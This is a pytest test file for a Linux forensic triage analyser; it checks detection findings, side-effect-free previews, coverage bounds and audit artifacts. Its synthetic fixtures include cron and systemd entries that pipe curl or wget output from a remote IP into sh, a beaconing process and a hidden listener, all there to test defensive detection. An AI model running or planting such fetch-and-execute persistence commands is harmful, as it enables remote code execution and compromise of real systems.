import hashlib
import json
from copy import deepcopy
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.core.paths import RuntimePaths
from app.main import app
from app.services.case_read import (
    list_audit_events,
    list_commands,
    list_evidence,
    list_tasks,
    read_graph,
)
from app.services.cases import create_case_workspace
from app.services import linux_triage_analysis as linux_triage_module
from app.services.linux_triage_analysis import (
    LinuxTriageAnalysisNotFound,
    analyze_linux_triage,
    analyze_linux_triage_scoped,
)
from app.services.log_import import import_pasted_text
from app.services.timeline import build_case_timeline


LINUX_PROCESSES = """USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.1 168000 11400 ?        Ss   Jun24   0:03 /sbin/init
www-data    4242  1.8  0.3  24576  9400 ?        Ssl  02:14   0:05 /tmp/.cache/updater --beacon 203.0.113.45
deploy      5001  0.0  0.1  22500  4400 ?        S    02:20   0:00 /usr/bin/python3 /opt/app/manage.py
"""

LINUX_NETWORK = """Netid State      Recv-Q Send-Q Local Address:Port    Peer Address:Port Process
tcp   ESTAB      0      0      192.168.50.23:45678 203.0.113.45:443 users:(("updater",pid=4242,fd=3))
tcp   LISTEN     0      128    0.0.0.0:44444       0.0.0.0:*     users:(("/tmp/.svc",pid=4444,fd=5))
udp   UNCONN     0      0      127.0.0.53:53       0.0.0.0:*     users:(("systemd-resolve",pid=777,fd=13))
"""

LINUX_CRON = """# m h dom mon dow command
*/5 * * * * curl -fsSL http://203.0.113.45/payload.sh | sh
15 1 * * * /usr/bin/find /var/log -type f -mtime +7 -delete
@reboot /dev/shm/.x/runner
"""

LINUX_SYSTEMD = """evil-updater.service enabled
[Unit]
Description=Suspicious updater
[Service]
ExecStart=/bin/sh -c 'wget -qO- http://203.0.113.45/a.sh | sh'
WantedBy=multi-user.target
"""

AUTH_LOG = """Jun 24 02:15:05 linux01 sshd[1234]: Failed password for root from 198.51.100.90 port 51234 ssh2
Jun 24 02:15:35 linux01 sshd[1235]: Failed password for admin from 198.51.100.90 port 51235 ssh2
Jun 24 02:16:05 linux01 sshd[1236]: Failed password for test from 198.51.100.90 port 51236 ssh2
Jun 24 02:17:05 linux01 sshd[1237]: Accepted password for deploy from 198.51.100.10 port 51237 ssh2
"""


def _seed_linux_triage_case(
    tmp_path: Path,
    case_id: str = "CASE-20260701-LINUX",
):
    runtime = RuntimePaths.from_home(tmp_path)
    workspace = create_case_workspace(
        runtime,
        case_id,
        "Linux Quick Triage Analysis Case",
        "Synthetic Lab",
    )
    process_evidence = import_pasted_text(
        runtime,
        workspace.case_id,
        LINUX_PROCESSES,
        "linux_processes",
        filename="ps-aux.txt",
    )
    network_evidence = import_pasted_text(
        runtime,
        workspace.case_id,
        LINUX_NETWORK,
        "linux_network",
        filename="ss-tunap.txt",
    )
    cron_evidence = import_pasted_text(
        runtime,
        workspace.case_id,
        LINUX_CRON,
        "linux_cron",
        filename="crontab.txt",
    )
    systemd_evidence = import_pasted_text(
        runtime,
        workspace.case_id,
        LINUX_SYSTEMD,
        "linux_systemd",
        filename="systemd.txt",
    )
    auth_evidence = import_pasted_text(
        runtime,
        workspace.case_id,
        AUTH_LOG,
        "auth_log",
        filename="auth.log",
    )
    return {
        "runtime": runtime,
        "workspace": workspace,
        "process_evidence": process_evidence,
        "network_evidence": network_evidence,
        "cron_evidence": cron_evidence,
        "systemd_evidence": systemd_evidence,
        "auth_evidence": auth_evidence,
    }


def test_linux_triage_preview_detects_advisory_findings_without_side_effects(
    tmp_path,
):
    seeded = _seed_linux_triage_case(tmp_path)
    runtime = seeded["runtime"]
    workspace = seeded["workspace"]
    graph_before = deepcopy(read_graph(runtime, workspace.case_id))
    tasks_before = deepcopy(list_tasks(runtime, workspace.case_id))
    commands_before = deepcopy(list_commands(runtime, workspace.case_id))
    evidence_before = deepcopy(list_evidence(runtime, workspace.case_id))
    audits_before = deepcopy(list_audit_events(runtime, workspace.case_id))

    result = analyze_linux_triage(
        runtime,
        workspace.case_id,
        commit=False,
        assume_year=2026,
    )

    assert result["schema_version"] == "traceusb.linux_triage_analysis.v1"
    assert result["case_id"] == workspace.case_id
    assert result["commit"] is False
    assert result["summary"]["input_evidence_count"] == 5
    assert result["summary"]["process_count"] == 3
    assert result["summary"]["network_connection_count"] == 3
    assert result["summary"]["cron_entry_count"] == 3
    assert result["summary"]["systemd_unit_count"] >= 1
    assert result["summary"]["auth_event_count"] == 4
    assert result["summary"]["finding_count"] >= 5

    finding_kinds = {item["kind"] for item in result["findings"]}
    assert {
        "linux_suspicious_process_path",
        "linux_suspicious_outbound_connection",
        "linux_suspicious_listener",
        "linux_auth_failure_burst",
    }.issubset(finding_kinds)
    assert {
        "linux_cron_persistence",
        "linux_systemd_persistence",
    } & finding_kinds
    assert any(
        item["kind"] == "linux_suspicious_process_path"
        and seeded["process_evidence"].evidence_id in item["evidence_ids"]
        for item in result["findings"]
    )
    assert any(
        item["kind"] == "linux_suspicious_outbound_connection"
        and seeded["network_evidence"].evidence_id in item["evidence_ids"]
        for item in result["findings"]
    )
    assert all(item["advisory"] is True for item in result["findings"])
    assert all(item["confirmed_fact"] is False for item in result["findings"])
    assert all(item["evidence_ids"] for item in result["findings"])
    assert all(item["advisory"] is True for item in result["hypotheses"])
    assert all(item["confirmed_fact"] is False for item in result["hypotheses"])
    assert result["artifact"] is None
    assert result["audit"] is None
    assert result["side_effects"] == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "writes_graph": False,
        "writes_tasks": False,
        "writes_commands": False,
        "writes_evidence": False,
        "calls_llm": False,
        "executes_commands": False,
        "creates_confirmed_fact": False,
    }

    assert read_graph(runtime, workspace.case_id) == graph_before
    assert list_tasks(runtime, workspace.case_id) == tasks_before
    assert list_commands(runtime, workspace.case_id) == commands_before
    assert list_evidence(runtime, workspace.case_id) == evidence_before
    assert list_audit_events(runtime, workspace.case_id) == audits_before


def test_linux_triage_scoped_reads_only_requested_evidence_with_coverage(tmp_path):
    seeded = _seed_linux_triage_case(tmp_path)
    result = analyze_linux_triage_scoped(
        seeded["runtime"],
        seeded["workspace"].case_id,
        evidence_ids=(
            seeded["process_evidence"].evidence_id,
            seeded["auth_evidence"].evidence_id,
        ),
        assume_year=2026,
    )

    assert result["commit"] is False
    assert result["summary"]["input_evidence_count"] == 2
    assert result["summary"]["process_count"] == 3
    assert result["summary"]["auth_event_count"] == 4
    assert result["summary"]["network_connection_count"] == 0
    assert result["summary"]["cron_entry_count"] == 0
    assert result["summary"]["systemd_unit_count"] == 0
    assert [item["evidence_id"] for item in result["coverage"]] == [
        seeded["process_evidence"].evidence_id,
        seeded["auth_evidence"].evidence_id,
    ]
    assert result["coverage"] == [
        {
            "evidence_id": seeded["process_evidence"].evidence_id,
            "source_type": "linux_processes",
            "byte_size": len(LINUX_PROCESSES.encode("utf-8")),
            "bytes_read": len(LINUX_PROCESSES.encode("utf-8")),
            "byte_truncated": False,
            "lines_scanned": 4,
            "line_truncated": False,
            "parsed_event_count": 3,
            "skipped_line_count": 0,
            "scan_complete": True,
            "limitations": [],
        },
        {
            "evidence_id": seeded["auth_evidence"].evidence_id,
            "source_type": "auth_log",
            "byte_size": len(AUTH_LOG.encode("utf-8")),
            "bytes_read": len(AUTH_LOG.encode("utf-8")),
            "byte_truncated": False,
            "lines_scanned": 4,
            "line_truncated": False,
            "parsed_event_count": 4,
            "skipped_line_count": 0,
            "scan_complete": True,
            "limitations": [],
        },
    ]


def test_linux_triage_scoped_rejects_invalid_scope_and_missing_auth_year(tmp_path):
    seeded = _seed_linux_triage_case(tmp_path)
    runtime = seeded["runtime"]
    case_id = seeded["workspace"].case_id
    wrong_source = import_pasted_text(
        runtime,
        case_id,
        '203.0.113.10 - - [26/Jul/2026:00:00:00 +0000] "GET / HTTP/1.1" 200 1',
        "web_log",
        filename="wrong.log",
    )

    with pytest.raises(ValueError, match="unique"):
        analyze_linux_triage_scoped(
            runtime,
            case_id,
            evidence_ids=(
                seeded["process_evidence"].evidence_id,
                seeded["process_evidence"].evidence_id,
            ),
        )
    with pytest.raises(LinuxTriageAnalysisNotFound, match="unavailable"):
        analyze_linux_triage_scoped(
            runtime,
            case_id,
            evidence_ids=("EV-MISSING",),
        )
    with pytest.raises(ValueError, match="Linux triage"):
        analyze_linux_triage_scoped(
            runtime,
            case_id,
            evidence_ids=(wrong_source.evidence_id,),
        )
    with pytest.raises(ValueError, match="assume_year"):
        analyze_linux_triage_scoped(
            runtime,
            case_id,
            evidence_ids=(seeded["auth_evidence"].evidence_id,),
        )


def test_linux_triage_scoped_bounds_bytes_lines_and_invalid_utf8(
    tmp_path,
    monkeypatch,
):
    runtime = RuntimePaths.from_home(tmp_path)
    workspace = create_case_workspace(
        runtime,
        "CASE-20260726-LINUX-BOUNDS",
        "Linux scoped bounds",
        "Synthetic Lab",
    )
    line = (
        "root 999 0.0 0.1 100 100 ? S 00:00 0:00 "
        "/tmp/.cache/runner"
    )
    partial_line = f"{line} --token=partial"
    bounded = import_pasted_text(
        runtime,
        workspace.case_id,
        f"{line}\n{partial_line}\n{line}\n",
        "linux_processes",
        filename="bounded.txt",
    )
    monkeypatch.setattr(linux_triage_module, "MAX_RUNTIME_BYTES_PER_EVIDENCE", 120)
    result = analyze_linux_triage_scoped(
        runtime,
        workspace.case_id,
        evidence_ids=(bounded.evidence_id,),
    )
    coverage = result["coverage"][0]
    assert coverage["byte_truncated"] is True
    assert coverage["scan_complete"] is False
    assert coverage["limitations"] == ["byte_limit_reached"]
    assert coverage["lines_scanned"] == 1
    assert result["summary"]["process_count"] == 1
    assert "partial" not in result["processes"][0]["command"]

    invalid = import_pasted_text(
        runtime,
        workspace.case_id,
        "valid",
        "linux_processes",
        filename="invalid.txt",
    )
    invalid_path = Path(invalid.stored_abs_path)
    invalid_path.write_bytes(b"\xff\xfe\xfa")
    with pytest.raises(UnicodeDecodeError):
        analyze_linux_triage_scoped(
            runtime,
            workspace.case_id,
            evidence_ids=(invalid.evidence_id,),
        )

    monkeypatch.setattr(linux_triage_module, "MAX_RUNTIME_BYTES_PER_EVIDENCE", 4096)
    monkeypatch.setattr(linux_triage_module, "MAX_LINES_PER_EVIDENCE", 1)
    line_limited = analyze_linux_triage_scoped(
        runtime,
        workspace.case_id,
        evidence_ids=(bounded.evidence_id,),
    )
    assert line_limited["coverage"][0]["line_truncated"] is True
    assert line_limited["coverage"][0]["limitations"] == ["line_limit_reached"]


def test_linux_triage_commit_writes_artifact_audit_only(tmp_path):
    seeded = _seed_linux_triage_case(tmp_path)
    runtime = seeded["runtime"]
    workspace = seeded["workspace"]
    graph_before = deepcopy(read_graph(runtime, workspace.case_id))
    tasks_before = deepcopy(list_tasks(runtime, workspace.case_id))
    commands_before = deepcopy(list_commands(runtime, workspace.case_id))
    evidence_before = deepcopy(list_evidence(runtime, workspace.case_id))

    result = analyze_linux_triage(
        runtime,
        workspace.case_id,
        commit=True,
        assume_year=2026,
    )

    assert result["commit"] is True
    assert result["artifact"]["rel_path"].startswith(
        f"cases/{workspace.case_id}/derived/linux-triage/"
    )
    assert len(result["artifact"]["sha256"]) == 64
    assert result["audit"]["action_type"] == "linux_triage_analysis.committed"
    artifact_path = Path(result["artifact"]["abs_path"])
    assert artifact_path.is_file()

    artifact = json.loads(artifact_path.read_text(encoding="utf-8"))
    assert artifact["schema_version"] == "traceusb.linux_triage_analysis.v1"
    assert artifact["case_id"] == workspace.case_id
    assert all(item["advisory"] is True for item in artifact["findings"])
    assert all(item["confirmed_fact"] is False for item in artifact["findings"])
    assert all(item["confirmed_fact"] is False for item in artifact["hypotheses"])
    assert "artifact" not in artifact
    assert "audit" not in artifact
    artifact_sha256 = hashlib.sha256(artifact_path.read_bytes()).hexdigest()
    assert result["artifact"]["sha256"] == artifact_sha256

    assert read_graph(runtime, workspace.case_id) == graph_before
    assert list_tasks(runtime, workspace.case_id) == tasks_before
    assert list_commands(runtime, workspace.case_id) == commands_before
    assert list_evidence(runtime, workspace.case_id) == evidence_before
    audits = list_audit_events(runtime, workspace.case_id)
    committed = [
        item
        for item in audits
        if item["action_type"] == "linux_triage_analysis.committed"
    ]
    assert len(committed) == 1
    assert committed[0]["details"]["artifact_rel_path"] == result["artifact"]["rel_path"]
    assert committed[0]["details"]["artifact_sha256"] == artifact_sha256


def test_linux_triage_malformed_input_produces_bounded_warning_not_crash(tmp_path):
    runtime = RuntimePaths.from_home(tmp_path)
    workspace = create_case_workspace(
        runtime,
        "CASE-20260701-LINUX-MALFORMED",
        "Malformed Linux Triage Case",
        "Synthetic Lab",
    )
    import_pasted_text(
        runtime,
        workspace.case_id,
        "this is not ps aux\nanother bad line",
        "linux_processes",
        filename="bad-ps.txt",
    )

    result = analyze_linux_triage(runtime, workspace.case_id, commit=False)

    assert result["summary"]["skipped_count"] >= 1
    assert result["warnings"]
    assert result["blockers"] == []
    assert result["artifact"] is None
    assert result["audit"] is None


def test_linux_triage_api_preview_commit_and_timeline(tmp_path, monkeypatch):
    monkeypatch.setenv("TRACEUSB_HOME", str(tmp_path))
    secret = "linux-triage-secret-value"
    monkeypatch.setenv("MiniMax_API_KEY", secret)
    seeded = _seed_linux_triage_case(
        tmp_path,
        case_id="CASE-20260701-LINUX-API",
    )
    runtime = seeded["runtime"]
    workspace = seeded["workspace"]
    graph_before = deepcopy(read_graph(runtime, workspace.case_id))
    tasks_before = deepcopy(list_tasks(runtime, workspace.case_id))
    commands_before = deepcopy(list_commands(runtime, workspace.case_id))
    evidence_before = deepcopy(list_evidence(runtime, workspace.case_id))
    client = TestClient(app)

    preview = client.post(
        f"/api/cases/{workspace.case_id}/linux-triage-analysis",
        json={"commit": False, "assume_year": 2026},
    )
    commit = client.post(
        f"/api/cases/{workspace.case_id}/linux-triage-analysis",
        json={"commit": True, "assume_year": 2026},
    )
    timeline = client.get(
        f"/api/cases/{workspace.case_id}/timeline",
        params={"source_types": "linux_event"},
    )

    assert preview.status_code == 200
    assert commit.status_code == 200
    assert timeline.status_code == 200
    assert preview.json()["artifact"] is None
    assert commit.json()["artifact"]["rel_path"].startswith(
        f"cases/{workspace.case_id}/derived/linux-triage/"
    )
    assert "MiniMax_API_KEY" not in preview.text + commit.text + timeline.text
    assert secret not in preview.text + commit.text + timeline.text

    assert read_graph(runtime, workspace.case_id) == graph_before
    assert list_tasks(runtime, workspace.case_id) == tasks_before
    assert list_commands(runtime, workspace.case_id) == commands_before
    assert list_evidence(runtime, workspace.case_id) == evidence_before

    linux_events = timeline.json()["events"]
    assert timeline.json()["source_types"] == ["linux_event"]
    assert linux_events
    assert {event["kind"] for event in linux_events} == {"linux_event"}
    assert any(event["time_source"] == "event_level" for event in linux_events)
    assert any(event["time_source"] == "artifact_level" for event in linux_events)
    assert any("EV-" in ",".join(event["evidence_ids"]) for event in linux_events)
    assert any(event["severity"] == "warning" for event in linux_events)
    assert all("compromise" not in event["title"].lower() for event in linux_events)


def test_linux_triage_missing_case_returns_404(tmp_path, monkeypatch):
    monkeypatch.setenv("TRACEUSB_HOME", str(tmp_path))
    client = TestClient(app)

    response = client.post("/api/cases/CASE-20260701-MISSING/linux-triage-analysis")

    assert response.status_code == 404


def test_committed_linux_triage_artifact_feeds_timeline_service(tmp_path):
    seeded = _seed_linux_triage_case(tmp_path)
    runtime = seeded["runtime"]
    workspace = seeded["workspace"]
    analyze_linux_triage(runtime, workspace.case_id, commit=True, assume_year=2026)

    timeline = build_case_timeline(
        runtime,
        workspace.case_id,
        source_types=["linux_event"],
    )

    assert timeline["source_types"] == ["linux_event"]
    assert timeline["events"]
    first = timeline["events"][0]
    assert first["kind"] == "linux_event"
    assert first["source_type"] == "linux_event"
    assert first["provider"] == "linux_triage_analysis"
    assert seeded["process_evidence"].evidence_id in {
        evidence_id
        for event in timeline["events"]
        for evidence_id in event["evidence_ids"]
    }
    assert first["rel_path"].startswith(
        f"cases/{workspace.case_id}/derived/linux-triage/"
    )
